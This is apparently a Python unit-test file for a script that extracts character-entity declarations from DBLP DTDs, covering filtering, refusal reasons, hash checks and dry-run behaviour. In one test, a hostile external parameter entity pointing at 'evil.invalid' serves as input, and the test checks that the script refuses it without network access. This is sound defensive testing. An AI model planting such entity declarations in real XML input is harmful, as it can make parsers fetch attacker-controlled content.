"""Tests for datasets/scripts/derive_dblp_declarations.py (policy dblp-dtd-declarations-v1) on SYNTHETIC DTDs only.

Nothing here reads datasets/cache (a module-level guard fails any attempt) or opens a network connection.
"""
import _egress_guard  # noqa: F401  (first statement: the runtime egress guard, _egress_guard/__init__.py)
import ast
import builtins
import hashlib
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import dataset_test_support as support
import dblp_raw_fixtures as fx

import derive_dblp_declarations as dd

SCRIPT = support.SCRIPTS_DIR / "derive_dblp_declarations.py"
_patches = []


def setUpModule():
    _patches.extend(fx.guard_real_cache())


def tearDownModule():
    for patcher in _patches:
        patcher.stop()


class Base(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.tmp = Path(self._tmp.name)

    def derive(self, dtd):
        return dd.derive(fx.decl_policy(), dtd)

    def run_derivation(self, dtd, output=None, policy=None):
        path = self.tmp / "in.dtd"
        path.write_bytes(dtd)
        out, err = io.StringIO(), io.StringIO()
        code = dd.run_derivation(
            policy or fx.decl_policy(), repo_root=self.tmp, dtd_path=path, output_path=output or self.tmp / "out" / "decl.dtd",
            check_policy_file=False, out=out, err=err,
        )
        return code, out.getvalue(), err.getvalue()


class Filter(Base):
    MIXED = (
        b'<!ENTITY % pe "author">\n'
        b'<!ENTITY ext SYSTEM "x.ent">\n'
        b'<!ENTITY pub PUBLIC "-//x//y" "y.ent">\n'
        b'<!NOTATION gif SYSTEM "gif">\n'
        b'<!ENTITY pic SYSTEM "p.gif" NDATA gif>\n'
        b'<!ENTITY lt2 "&#60;">\n'
        b'<!ENTITY mk "a&#60;b">\n'
        b'<!ENTITY nest "&#38;eacute;">\n'
        b'<!ENTITY empty "">\n'
        b'<!ENTITY long "abcdefghijklmnopq">\n'
        b'<!ENTITY eacute "&#233;">\n'
        b'<!ENTITY eacute "&#234;">\n'
        b'<!ENTITY two "&#xE9;&#x301;">\n'
        b'<!ENTITY plain "ss">\n'
    )

    def test_only_general_character_entities_are_kept(self):
        data, report = self.derive(self.MIXED)
        table = dd.parse_declarations(data.decode("ascii"), strict=True)
        self.assertEqual({"eacute": (233,), "two": (0xE9, 0x301), "plain": (115, 115)}, table)
        reasons = {item["name"]: item["reason"] for item in report["excluded"]}
        self.assertEqual("PARAMETER_ENTITY", reasons["pe"])
        self.assertEqual("EXTERNAL_ENTITY", reasons["ext"])
        self.assertEqual("EXTERNAL_ENTITY", reasons["pub"])
        self.assertEqual("UNPARSED_ENTITY", reasons["pic"])
        self.assertEqual("MARKUP_IN_VALUE", reasons["lt2"])
        self.assertEqual("MARKUP_IN_VALUE", reasons["mk"])
        self.assertEqual("NESTED_REFERENCE", reasons["nest"])
        self.assertEqual("EMPTY_VALUE", reasons["empty"])
        self.assertEqual("VALUE_TOO_LONG", reasons["long"])
        self.assertEqual(3, report["included"])

    def test_the_first_binding_wins_and_values_are_character_references(self):
        data, _ = self.derive(self.MIXED)
        text = data.decode("ascii")
        self.assertIn('<!ENTITY eacute "&#233;">\n', text)
        self.assertNotIn("&#234;", text)
        self.assertIn('<!ENTITY plain "&#115;&#115;">\n', text)
        for word in ("SYSTEM", "PUBLIC", "NDATA", "<!ENTITY %", "<!ELEMENT", "<!ATTLIST", "<!NOTATION"):
            self.assertNotIn(word, text)

    def test_the_header_records_the_dtd_hash_doi_license_and_counts(self):
        data, report = self.derive(fx.SYNTH_DTD)
        text = data.decode("ascii")
        self.assertIn(f"Source DTD SHA-256: {fx.SYNTH_DTD_SHA};", text)
        self.assertIn("DROPS DOI 10.4230/dblp.xml.dtd.2023-06-28", text)
        self.assertIn("License note:", text)
        self.assertIn("Entities: 4 included.", text)
        self.assertEqual(hashlib.sha256(data).hexdigest(), report["output_sha256"])
        self.assertTrue(all(byte < 0x80 for byte in data))

    def test_an_external_parameter_reference_in_the_dtd_refuses_and_fetches_nothing(self):
        dtd = fx.SYNTH_DTD + b'<!ENTITY % more SYSTEM "http://evil.invalid/more.dtd">\n%more;\n'
        with mock.patch("socket.socket.connect", side_effect=AssertionError("network")):
            with self.assertRaises(dd.Refusal) as caught:
                self.derive(dtd)
        self.assertIn("EXTERNAL_RESOURCE_REJECTED", str(caught.exception))

    def test_a_dtd_with_no_character_entity_is_refused(self):
        with self.assertRaises(dd.Refusal):
            self.derive(b'<!ENTITY % pe "x">\n<!ELEMENT dblp ANY>\n')

    def test_an_unparseable_dtd_is_refused(self):
        with self.assertRaises(dd.Refusal):
            self.derive(b'<!ENTITY broken "x>\n')

    def test_the_output_cap_is_enforced(self):
        policy = fx.decl_policy()
        policy["output"]["max_bytes"] = 200
        with self.assertRaises(dd.Refusal) as caught:
            dd.derive(policy, fx.SYNTH_DTD)
        self.assertIn("above 200", str(caught.exception))


class J01Rules(unittest.TestCase):
    CASES = (
        ('<!ENTITY % pe "x">', "PARAMETER_ENTITY"),
        ("%pe;", "PARAMETER_ENTITY"),
        ('<!ENTITY e SYSTEM "x">', "EXTERNAL_ENTITY"),
        ('<!ENTITY e "x" NDATA n>', "EXTERNAL_ENTITY"),
        ('<!ENTITY e "a<b">', "MARKUP_IN_VALUE"),
        ('<!ENTITY e "&#60;">', "MARKUP_IN_VALUE"),
        ('<!ENTITY e "&other;">', "NESTED_REFERENCE"),
        ('<!ENTITY e "&#38;">', "NESTED_REFERENCE"),
        ('<!ENTITY e "50%">', "PARAMETER_ENTITY"),
        ('<!ENTITY amp "&#38;">', "REDEFINITION"),
        ('<!ENTITY e "&#233;">\n<!ENTITY e "&#234;">', "REDEFINITION"),
        ('<!ENTITY e "abcdefghijklmnopq">', "VALUE_TOO_LONG"),
        ('<!ENTITY 1e "x">', "MALFORMED_DECLARATION"),
        ('<!ENTITY e x>', "MALFORMED_DECLARATION"),
        ("text", "MALFORMED_DECLARATION"),
        ('<!ENTITY e "&#0;">', "MALFORMED_DECLARATION"),
    )

    def test_each_j01_refusal_reason(self):
        for text, reason in self.CASES:
            with self.subTest(text=text):
                with self.assertRaises(dd.DeclarationsRefused) as caught:
                    dd.parse_declarations(text)
                self.assertEqual(reason, caught.exception.reason)

    def test_an_equal_redeclaration_and_ignored_declarations_are_accepted_like_j01(self):
        table = dd.parse_declarations('<!-- c --><?pi x?><!ELEMENT a ANY><!ATTLIST a b CDATA ">"><!ENTITY e "&#233;"><!ENTITY e "&#xe9;">')
        self.assertEqual({"e": (233,)}, table)

    def test_strict_form_accepts_only_comments_and_entities(self):
        for text in ("<!ELEMENT a ANY>", "<?pi x?>", '<!ENTITY e "">', "<!-- a -- b -->"):
            with self.subTest(text=text):
                with self.assertRaises(dd.DeclarationsRefused):
                    dd.parse_declarations(text, strict=True)

    def test_too_many_entities_and_table_size(self):
        rules = dict(dd.POLICY["j01_entity_table_rules"], max_entity_count=2)
        with self.assertRaises(dd.DeclarationsRefused) as caught:
            dd.parse_declarations('<!ENTITY a "x"><!ENTITY b "x"><!ENTITY c "x">', rules=rules)
        self.assertEqual("TOO_MANY_ENTITIES", caught.exception.reason)
        rules = dict(dd.POLICY["j01_entity_table_rules"], max_entity_table_bytes=20)
        with self.assertRaises(dd.DeclarationsRefused) as caught:
            dd.parse_declarations('<!ENTITY abc "xyz"><!ENTITY def "xyz">', rules=rules)
        self.assertEqual("TABLE_TOO_LARGE", caught.exception.reason)


class Execution(Base):
    def test_a_derivation_writes_one_file_create_exclusive(self):
        output = self.tmp / "out" / "decl.dtd"
        code, out, _ = self.run_derivation(fx.SYNTH_DTD, output)
        self.assertEqual(0, code)
        self.assertIn("declarations=CREATED", out)
        self.assertEqual(["decl.dtd"], [p.name for p in output.parent.iterdir()])

    def test_an_existing_output_refuses_before_the_dtd_is_read(self):
        output = self.tmp / "out" / "decl.dtd"
        self.assertEqual(0, self.run_derivation(fx.SYNTH_DTD, output)[0])
        first = output.read_bytes()
        for existing in (first, b"<!-- different -->\n"):
            with self.subTest(identical=existing == first):
                output.write_bytes(existing)
                with mock.patch.object(dd, "read_dtd", side_effect=AssertionError("the DTD was read")), mock.patch.object(
                    dd, "collect_entity_declarations", side_effect=AssertionError("parsed")
                ):
                    code, _, err = self.run_derivation(fx.SYNTH_DTD, output)
                self.assertEqual(dd.EXIT_REFUSED, code)
                self.assertIn("derived once", err)
                self.assertEqual(existing, output.read_bytes())

    def test_size_and_hash_are_verified_before_parsing(self):
        policy = fx.decl_policy()
        policy["dtd"]["byte_size_recorded_in_manifest"] = len(fx.SYNTH_DTD) + 1
        with mock.patch.object(dd, "collect_entity_declarations", side_effect=AssertionError("parsed")):
            code, _, err = self.run_derivation(fx.SYNTH_DTD, policy=policy)
        self.assertEqual(dd.EXIT_REFUSED, code)
        self.assertIn("not the manifest value", err)
        policy = fx.decl_policy()
        policy["dtd"]["sha256_recorded_in_manifest"] = "0" * 64
        with mock.patch.object(dd, "collect_entity_declarations", side_effect=AssertionError("parsed")):
            code, _, err = self.run_derivation(fx.SYNTH_DTD, policy=policy)
        self.assertEqual(dd.EXIT_REFUSED, code)
        self.assertIn("sha256", err)
        self.assertFalse((self.tmp / "out").exists())

    def test_the_read_is_bounded(self):
        policy = fx.decl_policy()
        policy["dtd"]["max_read_bytes"] = 10
        code, _, err = self.run_derivation(fx.SYNTH_DTD, policy=policy)
        self.assertEqual(dd.EXIT_REFUSED, code)
        self.assertIn("read bound", err)

    def test_output_inside_the_acquisition_cache_is_refused(self):
        code, _, err = self.run_derivation(fx.SYNTH_DTD, self.tmp / "datasets" / "cache" / "dblp" / "x.dtd")
        self.assertEqual(dd.EXIT_REFUSED, code)
        self.assertIn("acquisition cache", err)
        self.assertFalse((self.tmp / "datasets" / "cache" / "dblp" / "x.dtd").exists())


class ShippedPolicy(unittest.TestCase):
    def test_the_policy_file_equals_the_constants(self):
        text = (support.REPO_ROOT / dd.POLICY_RELATIVE_PATH).read_bytes()
        self.assertEqual(dd.POLICY, json.loads(text))

    def test_the_dtd_identity_equals_the_manifest_record(self):
        artifacts = support.real_manifest()["datasets"]["dblp"]["locally_acquired_artifacts"]
        dtd = next(a for a in artifacts if a["artifact_id"] == "dblp-dtd-2023-06-28")
        self.assertEqual(dtd["file_sha256"], dd.POLICY["dtd"]["sha256_recorded_in_manifest"])
        self.assertEqual(dtd["byte_size"], dd.POLICY["dtd"]["byte_size_recorded_in_manifest"])
        self.assertEqual(dtd["local_path"], dd.POLICY["dtd"]["local_path"])
        self.assertEqual("03ec35cb34a4227572a0e89da407b06b6e44a6cc23e19cabc3b49b702a5f897d", dd.DTD_SHA256)

    def test_the_shipped_limits(self):
        self.assertEqual(64 * 1024, dd.POLICY["output"]["max_bytes"])
        self.assertEqual("datasets/samples/dblp-raw/dblp-2023-06-28.char-entities.dtd", dd.DEFAULT_OUTPUT)
        rules = dd.POLICY["j01_entity_table_rules"]
        self.assertEqual((4096, 16, 1024 * 1024), (rules["max_entity_count"], rules["max_entity_value_code_points"], rules["max_entity_table_bytes"]))


class Inert(Base):
    def test_default_invocation_reads_and_writes_nothing(self):
        boom = AssertionError("file access")
        out = io.StringIO()
        with mock.patch("builtins.open", side_effect=boom), mock.patch("io.open", side_effect=boom), mock.patch(
            "os.open", side_effect=boom
        ), mock.patch.object(Path, "mkdir", side_effect=boom), mock.patch.object(dd, "derive", side_effect=boom):
            code = dd.main([], out=out)
        self.assertEqual(0, code)
        self.assertIn("nothing was read and nothing was written", out.getvalue())
        self.assertIn("python3 -B datasets/scripts/derive_dblp_declarations.py --execute-derivation", out.getvalue())

    def test_the_default_script_run_creates_no_file(self):
        before = sorted(p.name for p in self.tmp.iterdir())
        result = subprocess.run([sys.executable, "-B", str(SCRIPT)], capture_output=True, text=True, cwd=self.tmp, timeout=60, check=False)
        self.assertEqual(0, result.returncode, result.stderr)
        self.assertIn("DRY RUN", result.stdout)
        self.assertEqual(before, sorted(p.name for p in self.tmp.iterdir()))

    def test_path_options_alone_do_nothing(self):
        with mock.patch.object(dd, "run_derivation", side_effect=AssertionError("run")):
            self.assertEqual(dd.EXIT_USAGE, dd.main(["--dtd", "x"], err=io.StringIO()))

    def test_the_script_writes_only_through_create_exclusive_helpers(self):
        tree = ast.parse(SCRIPT.read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "open":
                for argument in node.args[1:2]:
                    if isinstance(argument, ast.Constant):
                        self.assertNotIn("w", argument.value)
                        self.assertNotIn("a", argument.value)


if __name__ == "__main__":
    unittest.main()
